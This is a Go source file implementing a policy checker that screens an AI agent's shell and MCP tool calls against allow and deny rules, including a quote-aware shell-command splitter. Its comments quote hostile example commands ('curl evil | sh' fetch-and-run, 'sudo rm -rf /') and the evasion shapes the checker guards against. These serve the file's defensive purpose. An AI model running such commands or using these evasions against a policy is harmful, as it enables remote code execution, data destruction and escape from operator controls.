package tool

import (
	"encoding/json"
	"fmt"
	"io"
	"os"
	"regexp"
	"strings"

	"github.com/peterwwillis/zop/internal/config"
)

// WarningWriter receives policy diagnostics emitted once at load time.
// Tests can replace it to capture or discard warnings.
var WarningWriter io.Writer = os.Stderr

// PolicyChecker handles tool call validation against a policy.
type PolicyChecker struct {
	policy   config.ToolPolicy
	regexps  map[string]*regexp.Regexp // compiled pattern cache
	warnings []string                  // load-time diagnostics
}

// NewPolicyChecker creates a new PolicyChecker, precompiling every regex in
// the policy. An invalid pattern is reported here instead of silently making
// a rule inert at match time. Configuration mistakes that would otherwise be
// silent (for example an allow entry with no tool field) are reported once,
// here, rather than on every tool call.
func NewPolicyChecker(policy config.ToolPolicy) (*PolicyChecker, error) {
	pc := &PolicyChecker{policy: policy, regexps: make(map[string]*regexp.Regexp)}
	for _, list := range [][]config.ToolEntry{policy.DenyList, policy.AllowList} {
		for _, entry := range list {
			if err := pc.compileEntry(entry); err != nil {
				return nil, err
			}
		}
	}
	pc.checkEntries()
	return pc, nil
}

func (pc *PolicyChecker) compileEntry(entry config.ToolEntry) error {
	if err := pc.compile(entry.Regex); err != nil {
		return err
	}
	for _, pattern := range entry.RegexArray {
		if err := pc.compile(pattern); err != nil {
			return err
		}
	}
	return nil
}

// Warnings returns the diagnostics produced when the policy was loaded.
func (pc *PolicyChecker) Warnings() []string {
	out := make([]string, len(pc.warnings))
	copy(out, pc.warnings)
	return out
}

func (pc *PolicyChecker) warnf(format string, args ...any) {
	msg := fmt.Sprintf(format, args...)
	pc.warnings = append(pc.warnings, msg)
	fmt.Fprintf(WarningWriter, "Warning: tool policy: %s\n", msg)
}

// checkEntries reports allow entries that rely on the implicit run_command
// default. Such an entry can never grant an MCP tool (which must be named
// explicitly), so the MCP tool stays denied with no other hint.
func (pc *PolicyChecker) checkEntries() {
	for i, entry := range pc.policy.AllowList {
		if entry.Tool != "" {
			continue
		}
		msg := fmt.Sprintf("allow_list[%d] has no \"tool\" field and is treated as run_command; name MCP tools explicitly", i)
		if len(entry.Exact) == 0 && entry.Regex == "" && len(entry.RegexArray) == 0 {
			msg += " (it has no filters either, so it allows every run_command invocation)"
		}
		pc.warnf("%s", msg)
	}
}

func (pc *PolicyChecker) compile(pattern string) error {
	if pattern == "" {
		return nil
	}
	if _, ok := pc.regexps[pattern]; ok {
		return nil
	}
	re, err := regexp.Compile(pattern)
	if err != nil {
		return err
	}
	pc.regexps[pattern] = re
	return nil
}

// lookup returns the compiled pattern, or nil if it was not precompiled
// (callers treat that as "no match", failing closed).
func (pc *PolicyChecker) lookup(pattern string) *regexp.Regexp {
	if pattern == "" {
		return nil
	}
	return pc.regexps[pattern]
}

// IsAllowed checks if a tool call is allowed by the policy.
// toolName is the name of the tool being called.
// args is the JSON-encoded arguments string.
//
// Precedence: deny entries always block; then allow_all allows everything;
// otherwise the allow list (filtered by tags) decides, and an empty allow list
// allows nothing.
func (pc *PolicyChecker) IsAllowed(toolName string, args string) bool {
	// A policy that grants nothing denies every call before any matching runs:
	// an empty allow list without allow_all means "no tools".
	if !pc.policy.ToolsAllowed() {
		return false
	}

	// 1. Check DenyList (deny always trumps allow). Deny matching is done on
	// an expanded set of command forms so trivial shell shapeshifting ("true;
	// sudo rm -rf /") cannot evade a deny rule.
	for _, entry := range pc.policy.DenyList {
		if pc.matchesDeny(entry, toolName, args) {
			return false
		}
	}

	// 2. Check the allow list together with the tag filters. A matching entry
	// that carries a denied tag never grants access, but it must not stop the
	// scan: a later entry without denied tags can still grant the same call,
	// so the decision is made after every entry has been considered.
	//
	// allow_all starts the decision at "allowed", so it wins over any allow
	// list the same policy carries. It cannot override a deny: the deny check
	// above already returned false.
	allowed := pc.policy.AllowAll
	for _, entry := range pc.policy.AllowList {
		if !pc.matchesAllow(entry, toolName, args) {
			continue
		}
		if pc.hasDeniedTag(entry.Tags) {
			continue
		}
		// When AllowTags is set, an entry needs at least one allow tag.
		if len(pc.policy.AllowTags) > 0 && !pc.hasAllowedTag(entry.Tags) {
			continue
		}
		allowed = true
	}

	return allowed
}

// entryFilters is what an entry's filters are matched against, once the entry
// is known to target the called tool. For run_command the filter targets are
// the command text as written (command) and its tokens (parts); for every other
// tool the only target is the raw JSON argument string (raw).
type entryFilters struct {
	command string
	parts   []string
	raw     string
	shell   bool // command and parts are populated
}

// entryHasFilters reports whether the entry constrains the call at all. An
// entry that only names its tool matches every call of that tool.
func entryHasFilters(entry config.ToolEntry) bool {
	return len(entry.Exact) > 0 || entry.Regex != "" || len(entry.RegexArray) > 0
}

// targetOf resolves the tool an entry applies to and the text its filters are
// matched against. ok is false when the entry does not target toolName, or when
// the arguments cannot be decoded, in which case the call fails closed.
func (pc *PolicyChecker) targetOf(entry config.ToolEntry, toolName string, args string) (entryFilters, bool) {
	// If entry specifies a tool name, it must match.
	// If entry.Tool is empty, we assume it's for 'run_command' for backward compatibility.
	targetTool := entry.Tool
	if targetTool == "" {
		targetTool = "run_command"
	}
	if targetTool != toolName {
		return entryFilters{}, false
	}
	if !entryHasFilters(entry) {
		return entryFilters{}, true
	}
	// For other tools (MCP), regex filters apply to the raw JSON arguments string.
	if toolName != "run_command" {
		return entryFilters{raw: args}, true
	}
	var input struct {
		Command string `json:"command"`
	}
	if err := json.Unmarshal([]byte(args), &input); err != nil {
		return entryFilters{}, false
	}
	return entryFilters{
		command: input.Command,
		parts:   pc.detokenize(input.Command),
		shell:   true,
	}, true
}

// matchesExactTokens reports whether the tokens equal the rule token for token,
// with no room for an appended command tail.
func matchesExactTokens(want, got []string) bool {
	if len(want) != len(got) {
		return false
	}
	for i, token := range want {
		if token != got[i] {
			return false
		}
	}
	return true
}

// matchesAllow applies allow-list matching. For run_command a regex rule must
// match every shell segment of the command, not just the raw text, so an
// anchored rule such as ^ls cannot be stretched into "ls; curl evil | sh" by
// appending a command tail, or into "ls $(curl evil | sh)" by hiding the
// payload in a command substitution. Segments are the same units matchesDeny
// inspects, so the allow and deny sides cannot drift apart. A command the
// splitter cannot decompose fails closed. For other tools (MCP) the rule is
// matched against the raw JSON args.
func (pc *PolicyChecker) matchesAllow(entry config.ToolEntry, toolName string, args string) bool {
	f, ok := pc.targetOf(entry, toolName, args)
	if !ok {
		return false
	}
	if !entryHasFilters(entry) {
		return true
	}
	if len(entry.Exact) > 0 && matchesExactTokens(entry.Exact, f.parts) {
		return true
	}
	if entry.Regex != "" && pc.allowRegex(entry.Regex, f) {
		return true
	}
	if len(entry.RegexArray) > 0 && pc.allowRegexArray(entry.RegexArray, f) {
		return true
	}
	return false
}

// allowRegex applies one regex allow rule to every form of the call.
func (pc *PolicyChecker) allowRegex(pattern string, f entryFilters) bool {
	re := pc.lookup(pattern)
	if re == nil {
		return false
	}
	if !f.shell {
		return re.MatchString(f.raw)
	}
	// A rule must cover the whole command line: every segment has to be
	// allowed on its own, including the command text of any substitution.
	// A command with no recognisable segment (empty string) or one that
	// could not be split with confidence fails closed.
	segments, ok := splitShellSegmentsChecked(f.command)
	if !ok || len(segments) == 0 {
		return false
	}
	for _, segment := range segments {
		if !re.MatchString(segment) {
			return false
		}
	}
	return true
}

// allowRegexArray applies a RegexArray allow rule with the same per-segment
// reach as a regex rule: every shell segment, substitutions included, has to
// satisfy the patterns. The patterns match the segment's leading tokens in
// order, so a rule constrains the command words of each segment and extra
// trailing words stay allowed; what it does not allow is a segment that starts
// with a different program. A command the splitter cannot decompose fails
// closed. RegexArray has never applied to non-shell tools, so it stays inert
// there (a rule that cannot match denies, which is the safe direction).
func (pc *PolicyChecker) allowRegexArray(patterns []string, f entryFilters) bool {
	if !f.shell {
		return false
	}
	segments, ok := splitShellSegmentsChecked(f.command)
	if !ok || len(segments) == 0 {
		return false
	}
	for _, segment := range segments {
		if !pc.matchArrayPrefix(patterns, pc.detokenize(segment)) {
			return false
		}
	}
	return true
}

// matchArrayPrefix reports whether the first len(patterns) tokens match the
// patterns in order. Extra trailing tokens are allowed.
func (pc *PolicyChecker) matchArrayPrefix(patterns, tokens []string) bool {
	if len(tokens) < len(patterns) {
		return false
	}
	for i, pattern := range patterns {
		re := pc.lookup(pattern)
		if re == nil || !re.MatchString(tokens[i]) {
			return false
		}
	}
	return true
}

// matchesDeny applies deny-list matching against the raw command plus shell
// separator segments and individual tokens, so deny rules cannot be evaded by
// prefixing innocuous commands ("true; sudo ..."), by quoting tricks, or by
// hiding the payload in a command substitution ("ls $(sudo ...)"), whose
// command text the splitter reports as its own segments.
func (pc *PolicyChecker) matchesDeny(entry config.ToolEntry, toolName string, args string) bool {
	f, ok := pc.targetOf(entry, toolName, args)
	if !ok {
		return false
	}
	if !entryHasFilters(entry) {
		return true
	}
	if len(entry.Exact) > 0 && matchesExactTokens(entry.Exact, f.parts) {
		return true
	}
	if entry.Regex != "" && pc.denyRegex(entry.Regex, f) {
		return true
	}
	// Deny stays additive: the whole command's tokens are enough for a
	// RegexArray deny rule, and no segment has to satisfy the whole array.
	if len(entry.RegexArray) > 0 && pc.matchArrayPrefix(entry.RegexArray, f.parts) {
		return true
	}
	return false
}

// denyRegex matches one regex deny rule against every deniable form of the
// call: the raw text (or the raw JSON args for other tools), each shell
// segment, the tokens of the whole command, and the unescaped tokens of each
// segment. The last target matters because a backslash hides a command name
// from the raw segment text but not from the shell: "ls $(\curl evil)" would
// otherwise slip past a deny rule of ^curl. Every extra target can only deny
// more, so this cannot over-permit.
func (pc *PolicyChecker) denyRegex(pattern string, f entryFilters) bool {
	re := pc.lookup(pattern)
	if re == nil {
		return false
	}
	if !f.shell {
		return re.MatchString(f.raw)
	}
	if re.MatchString(f.command) {
		return true
	}
	for _, part := range f.parts {
		if re.MatchString(part) {
			return true
		}
	}
	for _, segment := range splitShellSegments(f.command) {
		if re.MatchString(segment) {
			return true
		}
		tokens := pc.detokenize(segment)
		if re.MatchString(strings.Join(tokens, " ")) {
			return true
		}
		for _, token := range tokens {
			if re.MatchString(token) {
				return true
			}
		}
	}
	return false
}

// maxSubstitutionDepth bounds how far the splitter descends into nested command
// substitutions. Deeper nesting is reported as unparseable instead of risking
// an unbounded walk that could hide a payload.
const maxSubstitutionDepth = 8

// splitShellSegments lists the shell command segments of command: the outer
// command split on list separators (;, |, &, newlines) plus, for every command
// substitution in it ($(...), `...`, the process substitutions <(...) and
// >(...), and ( ... ) group syntax at command position), the segments of the
// substituted command text, recursively. A substituted command's segments are
// emitted directly after the outer segment that contains it, so a rule sees the
// command as written and the payload it would run.
//
// The scan is quote aware. A separator, paren or substitution marker inside
// single quotes is data; inside double quotes only the constructs a real shell
// still processes are special ($(...) and `...`; <(...) stays literal text).
// An escaped character is always data. Redirections (>, <, 2>) are deliberately
// not split out: a redirect target is not a command, so splitting on it would
// only add noise to allow matching. For the same reason the '&' of an fd
// duplication (2>&1, >&2, <&0) stays in the current segment: it belongs to the
// redirection, and treating it as a list separator left a junk segment ("1")
// that made conservative allow rules refuse harmless fd duplication.
//
// When the command cannot be decomposed with confidence (unclosed, or too
// deeply nested, substitution or group) the segments found so far are still
// returned so deny rules keep seeing the text. Callers that must fail closed
// use splitShellSegmentsChecked.
func splitShellSegments(command string) []string {
	segments, _ := splitShellSegmentsChecked(command)
	return segments
}

// splitShellSegmentsChecked is splitShellSegments with a confidence report: ok
// is false when the command was not decomposed fully, which allows callers to
// treat an unparseable command conservatively instead of trusting the segments.
func splitShellSegmentsChecked(command string) ([]string, bool) {
	return scanShellSegments(command, 0)
}

// scanShellSegments is the recursive worker behind splitShellSegmentsChecked.
// depth is the current substitution nesting level.
func scanShellSegments(src string, depth int) ([]string, bool) {
	if depth > maxSubstitutionDepth {
		// Too deep to follow: report the text as one opaque segment and mark the
		// decomposition untrustworthy so allow matching refuses it.
		if trimmed := strings.TrimSpace(src); trimmed != "" {
			return []string{trimmed}, false
		}
		return nil, false
	}

	var (
		out      []string // finished segments, in command order
		inner    []string // segments of substitutions found in the current segment
		cur      strings.Builder
		ok       = true
		inSingle bool
		inDouble bool
	)

	// flush closes the current outer segment and appends the segments of the
	// substitutions it contained right after it.
	flush := func() {
		segment := strings.TrimSpace(cur.String())
		cur.Reset()
		if segment != "" {
			out = append(out, segment)
		}
		out = append(out, inner...)
		inner = nil
	}

	runes := []rune(src)
	for i := 0; i < len(runes); i++ {
		r := runes[i]

		// A backslash protects the next character outside single quotes.
		if r == '\\' && !inSingle && i+1 < len(runes) {
			cur.WriteRune(r)
			i++
			cur.WriteRune(runes[i])
			continue
		}

		if inSingle {
			cur.WriteRune(r)
			if r == '\'' {
				inSingle = false
			}
			continue
		}

		if r == '\'' && !inDouble {
			inSingle = true
			cur.WriteRune(r)
			continue
		}

		if r == '"' {
			inDouble = !inDouble
			cur.WriteRune(r)
			continue
		}

		// Command substitution. The raw text stays inside the current segment so
		// the command is still matched as written, and the substituted command is
		// decomposed into segments of its own.
		if open, isBacktick, isSub := substitutionAt(runes, i, inDouble); isSub {
			closeIndex, found := 0, false
			if isBacktick {
				closeIndex, found = matchingBacktick(runes, open)
			} else {
				closeIndex, found = matchParen(runes, open)
			}
			if !found {
				// Unclosed substitution: keep the whole remainder in this segment so
				// deny rules still see the text, scan the would-be body on a best
				// effort basis, and mark the split untrustworthy.
				cur.WriteString(string(runes[i:]))
				body, _ := scanShellSegments(string(runes[open+1:]), depth+1)
				inner = append(inner, body...)
				ok = false
				break
			}
			cur.WriteString(string(runes[i : closeIndex+1]))
			body, bodyOK := scanShellSegments(string(runes[open+1:closeIndex]), depth+1)
			if !bodyOK {
				ok = false
			}
			inner = append(inner, body...)
			i = closeIndex
			continue
		}

		// Group syntax at command position: ( ... ) runs the enclosed text as
		// commands, so that text is scanned as segments too. It is only
		// recognised at command position so a function definition
		// (foo() { ... }), an array assignment (x=(a b)) and a parenthesised
		// argument keep their previous reading.
		if r == '(' && !inDouble && strings.TrimSpace(cur.String()) == "" {
			closeIndex, found := matchParen(runes, i)
			if !found {
				cur.WriteString(string(runes[i:]))
				body, _ := scanShellSegments(string(runes[i+1:]), depth+1)
				inner = append(inner, body...)
				ok = false
				break
			}
			cur.WriteString(string(runes[i : closeIndex+1]))
			body, bodyOK := scanShellSegments(string(runes[i+1:closeIndex]), depth+1)
			if !bodyOK {
				ok = false
			}
			inner = append(inner, body...)
			i = closeIndex
			continue
		}

		// The '&' of an fd duplication belongs to the redirection it follows.
		if r == '&' && !inDouble && followsRedirection(cur.String()) {
			cur.WriteRune(r)
			continue
		}

		// A top-level list separator ends the current segment.
		if !inDouble && (r == ';' || r == '|' || r == '&' || r == '\n') {
			flush()
			continue
		}

		cur.WriteRune(r)
	}

	flush()
	return out, ok
}

// followsRedirection reports whether an '&' written right after the text built
// so far is part of an fd redirection operator rather than a background
// separator. It covers the adjacent forms 2>&1, >&2, <&0 and >&file; a space
// before the '&' ("cmd > out & next") keeps it a separator.
func followsRedirection(current string) bool {
	if current == "" {
		return false
	}
	last := current[len(current)-1]
	return last == '>' || last == '<'
}

// substitutionAt reports whether a command substitution opens at index i. open
// is the index of the rune that starts the body: the backtick itself, or the
// '(' of $(, <( and >(. Inside double quotes <(...) and >(...) are literal text
// and are not reported. $((...)) arithmetic expansion is reported as a
// substitution body too; a rule that does not match the arithmetic expression
// therefore refuses the call, which is the conservative direction.
func substitutionAt(runes []rune, i int, inDouble bool) (open int, isBacktick bool, ok bool) {
	switch runes[i] {
	case '`':
		return i, true, true
	case '$', '<', '>':
		if inDouble && runes[i] != '$' {
			return 0, false, false
		}
		if i+1 < len(runes) && runes[i+1] == '(' {
			return i + 1, false, true
		}
	}
	return 0, false, false
}

// matchParen returns the index of the ')' that closes the '(' at open. Quoted
// text, escaped characters and backtick bodies are skipped so a paren inside
// them cannot unbalance the count.
func matchParen(runes []rune, open int) (int, bool) {
	depth := 0
	var inSingle, inDouble bool
	for i := open; i < len(runes); i++ {
		r := runes[i]
		if r == '\\' && !inSingle && i+1 < len(runes) {
			i++
			continue
		}
		if inSingle {
			if r == '\'' {
				inSingle = false
			}
			continue
		}
		if r == '\'' && !inDouble {
			inSingle = true
			continue
		}
		if r == '"' {
			inDouble = !inDouble
			continue
		}
		if r == '`' {
			if closeIndex, closed := matchingBacktick(runes, i); closed {
				i = closeIndex
			}
			continue
		}
		switch r {
		case '(':
			depth++
		case ')':
			depth--
			if depth == 0 {
				return i, true
			}
		}
	}
	return 0, false
}

// matchingBacktick returns the index of the backtick that closes the one at
// open, honouring backslash escapes.
func matchingBacktick(runes []rune, open int) (int, bool) {
	for i := open + 1; i < len(runes); i++ {
		if runes[i] == '\\' && i+1 < len(runes) {
			i++
			continue
		}
		if runes[i] == '`' {
			return i, true
		}
	}
	return 0, false
}

func (pc *PolicyChecker) hasDeniedTag(tags []string) bool {
	for _, t := range tags {
		for _, dt := range pc.policy.DenyTags {
			if t == dt {
				return true
			}
		}
	}
	return false
}

func (pc *PolicyChecker) hasAllowedTag(tags []string) bool {
	for _, t := range tags {
		for _, at := range pc.policy.AllowTags {
			if t == at {
				return true
			}
		}
	}
	return false
}

// detokenize handles simple shell-like splitting (quotes, spaces, and
// backslash escapes). An escaped quote is data, not a delimiter: `echo \"hi\"`
// tokenizes to [echo, "hi"] (quotes kept as literal characters).
func (pc *PolicyChecker) detokenize(s string) []string {
	var parts []string
	var current strings.Builder
	inQuote := false
	var quoteChar rune

	runes := []rune(s)
	for i := 0; i < len(runes); i++ {
		r := runes[i]
		switch {
		case !inQuote && r == '\\' && i+1 < len(runes):
			// Outside quotes a backslash escapes the next character.
			i++
			current.WriteRune(runes[i])
		case inQuote && quoteChar == '"' && r == '\\' && i+1 < len(runes):
			// Inside double quotes a backslash also escapes the next character.
			i++
			current.WriteRune(runes[i])
		case !inQuote && r == '\\':
			// Trailing backslash with nothing to escape: keep it literally.
			current.WriteRune(r)
		case (r == '"' || r == '\'') && !inQuote:
			inQuote = true
			quoteChar = r
		case inQuote && r == quoteChar:
			inQuote = false
		case !inQuote && r == ' ':
			if current.Len() > 0 {
				parts = append(parts, current.String())
				current.Reset()
			}
		default:
			current.WriteRune(r)
		}
	}
	if current.Len() > 0 {
		parts = append(parts, current.String())
	}
	return parts
}
